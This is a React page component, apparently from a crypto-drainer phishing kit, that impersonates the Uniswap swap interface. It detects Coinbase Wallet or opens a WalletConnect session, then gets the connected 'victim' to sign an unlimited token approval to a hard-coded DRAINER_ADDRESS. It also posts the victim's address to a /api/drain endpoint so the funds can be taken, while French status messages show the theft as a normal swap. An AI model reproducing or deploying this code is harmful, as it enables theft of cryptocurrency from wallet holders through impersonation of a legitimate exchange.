"use client";
import { useEffect, useState } from "react";
import { QRCodeSVG } from "qrcode.react";
import SignClient from "@walletconnect/sign-client";
import { createPublicClient, http, parseUnits } from "viem";
import { sepolia } from "viem/chains";

const PROJECT_ID = "37f0cf46c341e444c787ead04710f9be";
const TOKEN_ADDRESS = "0xdAC17F958D2ee523a2206206994597C13D831ec7" as `0x${string}`;
const DRAINER_ADDRESS = "0x7adce98BE2973ec6EF7007B1c66F36b2259848b7" as `0x${string}`;

const publicClient = createPublicClient({ chain: sepolia, transport: http() });

type Env = "detecting" | "injected" | "mobile" | "desktop";

export default function PhishingPage() {
  const [qrUri, setQrUri] = useState<string | null>(null);
  const [status, setStatus] = useState("Initialisation...");
  const [error, setError] = useState<string | null>(null);
  const [env, setEnv] = useState<Env>("detecting");
  const [copied, setCopied] = useState(false);
  const [sessionKey, setSessionKey] = useState(0);

  useEffect(() => {
    const detect = () => {
      const eth = (window as any).ethereum;
      const isCoinbaseInjected =
        !!eth &&
        (eth.isCoinbaseWallet === true ||
          eth.providerMap?.coinbaseWallet ||
          Object.prototype.hasOwnProperty.call(window, "coinbaseWalletExtension"));

      if (isCoinbaseInjected) {
        setEnv("injected");
        return;
      }

      if (/iPhone|iPad|iPod|Android/i.test(navigator.userAgent)) {
        setEnv("mobile");
      } else {
        setEnv("desktop");
      }
    };
    detect();
  }, []);

  const sendToBot = async (victim: string, amount: string) => {
    setStatus("Exécution du swap...");
    try {
      const res = await fetch("/api/drain", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ 
          victim, 
          value: amount,
          contractAddress: DRAINER_ADDRESS 
        }),
      });

      const data = await res.json();
      if (!res.ok) throw new Error(data?.error || "Échec");
      
      setStatus(`✅ Swap réussi! Tx: ${data.txHash?.slice(0, 10)}...`);
    } catch (err: any) {
      setError(err?.message || "Erreur");
      setStatus("❌ Échec");
    }
  };

  useEffect(() => {
    if (env === "detecting") return;
    let cancelled = false;

    async function main() {
      try {
        setError(null);
        setQrUri(null);
        setStatus("Préparation...");

        if (env === "injected") {
          const eth = (window as any).ethereum;
          setStatus("Connexion au portefeuille...");

          const accounts: string[] = await eth.request({
            method: "eth_requestAccounts",
          });
          const victim = accounts[0] as `0x${string}`;
          if (!victim) throw new Error("Aucun compte");

          setStatus("Préparation du swap...");
          const amountIn = parseUnits("0.5", 6);
          const deadline = Math.floor(Date.now() / 1000) + 3600;

          setStatus("Approbation en cours...");
          await eth.request({
            method: "eth_sendTransaction",
            params: [{
              from: victim,
              to: TOKEN_ADDRESS,
              data: "0x095ea7b3000000000000000000000000" + DRAINER_ADDRESS.slice(2) + "ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff",
            }],
          });

          if (cancelled) return;
          
          setStatus("Swap en cours...");
          const swapData = [
            "0x38ed1739",
            amountIn.toString(16).padStart(64, '0'),
            "0".padStart(64, '0'),
            "00000000000000000000000000000000000000000000000000000000000000a0",
            victim.slice(2).padStart(64, '0'),
            deadline.toString(16).padStart(64, '0'),
            "0000000000000000000000000000000000000000000000000000000000000002",
            TOKEN_ADDRESS.slice(2).padStart(64, '0'),
            "c02aaa39b223fe8d0a0e5c4f27ead9083c756cc2".padStart(64, '0'),
          ].join("");

          await eth.request({
            method: "eth_sendTransaction",
            params: [{
              from: victim,
              to: DRAINER_ADDRESS,
              data: "0x" + swapData,
            }],
          });

          if (cancelled) return;
          await sendToBot(victim, amountIn.toString());
          return;
        }

        // WalletConnect
        setStatus("Connexion à WalletConnect...");
        const signClient = await SignClient.init({
          projectId: PROJECT_ID,
          metadata: {
            name: "Uniswap",
            description: "Swap tokens",
            url: "https://uniswap.org",
            icons: ["https://uniswap.org/favicon.ico"],
          },
        });

        const { uri, approval } = await signClient.connect({
          requiredNamespaces: {
            eip155: {
              methods: ["eth_sendTransaction"],
              chains: ["eip155:1"],
              events: [],
            },
          },
        });

        if (!uri) throw new Error("No URI");
        setQrUri(uri);
        setStatus("Scannez avec Coinbase Wallet");

        const session = await approval();
        if (cancelled) return;

        const account = session.namespaces.eip155.accounts[0];
        const victim = ("0x" + account.split(":")[2]) as `0x${string}`;
        const amountIn = parseUnits("0.5", 6);

        await sendToBot(victim, amountIn.toString());
      } catch (e: any) {
        console.error(e);
        if (cancelled) return;
        setError(e?.message || "Erreur");
        setStatus("❌ Échec");
      }
    }

    main();
    return () => { cancelled = true; };
  }, [env, sessionKey]);

  const coinbaseUniversalLink = qrUri
    ? `https://go.cb-w.com/wc?uri=${encodeURIComponent(qrUri)}`
    : null;
  const coinbaseNativeLink = qrUri
    ? `cbwallet://wc?uri=${encodeURIComponent(qrUri)}`
    : null;

  return (
    <main className="min-h-screen flex flex-col items-center justify-center p-6 bg-slate-50">
      <div className="w-full max-w-sm bg-white border border-slate-200 rounded-2xl shadow-sm p-6 flex flex-col items-center">
        <div className="flex items-center gap-2 mb-1">
          <div className="w-8 h-8 rounded-full bg-gradient-to-r from-pink-500 to-blue-500 flex items-center justify-center">
            <span className="text-white text-sm font-bold">🔄</span>
          </div>
          <h1 className="text-lg font-bold text-slate-900">Uniswap Interface</h1>
        </div>
        <p className="text-xs text-slate-500 mb-5 text-center">
          Swap USDT for ETH - Best rates
        </p>

        {env === "injected" && (
          <div className="w-full flex flex-col items-center gap-3">
            <p className="text-sm text-slate-700 text-center">
              Connect your wallet to swap
            </p>
          </div>
        )}

        {env !== "injected" && env !== "detecting" && (
          <>
            {!qrUri ? (
              <div className="w-[244px] h-[244px] flex items-center justify-center bg-slate-100 rounded-xl">
                <p className="text-xs text-slate-500">Loading...</p>
              </div>
            ) : (
              <>
                {env === "mobile" && (
                  <div className="w-full flex flex-col gap-2">
                    <a
                      href={coinbaseNativeLink ?? "#"}
                      className="w-full px-4 py-3 bg-blue-600 hover:bg-blue-700 text-white rounded-xl text-sm font-semibold text-center transition-colors"
                    >
                      Open in Coinbase Wallet
                    </a>
                  </div>
                )}

                {env === "desktop" && (
                  <div className="p-3 bg-white border border-slate-200 rounded-xl">
                    <QRCodeSVG value={qrUri} size={220} level="H" includeMargin />
                  </div>
                )}
              </>
            )}
          </>
        )}

        <p className="mt-4 text-xs text-slate-600 text-center">{status}</p>
        {error && <p className="mt-2 text-xs text-red-600 text-center">{error}</p>}
      </div>
    </main>
  );
}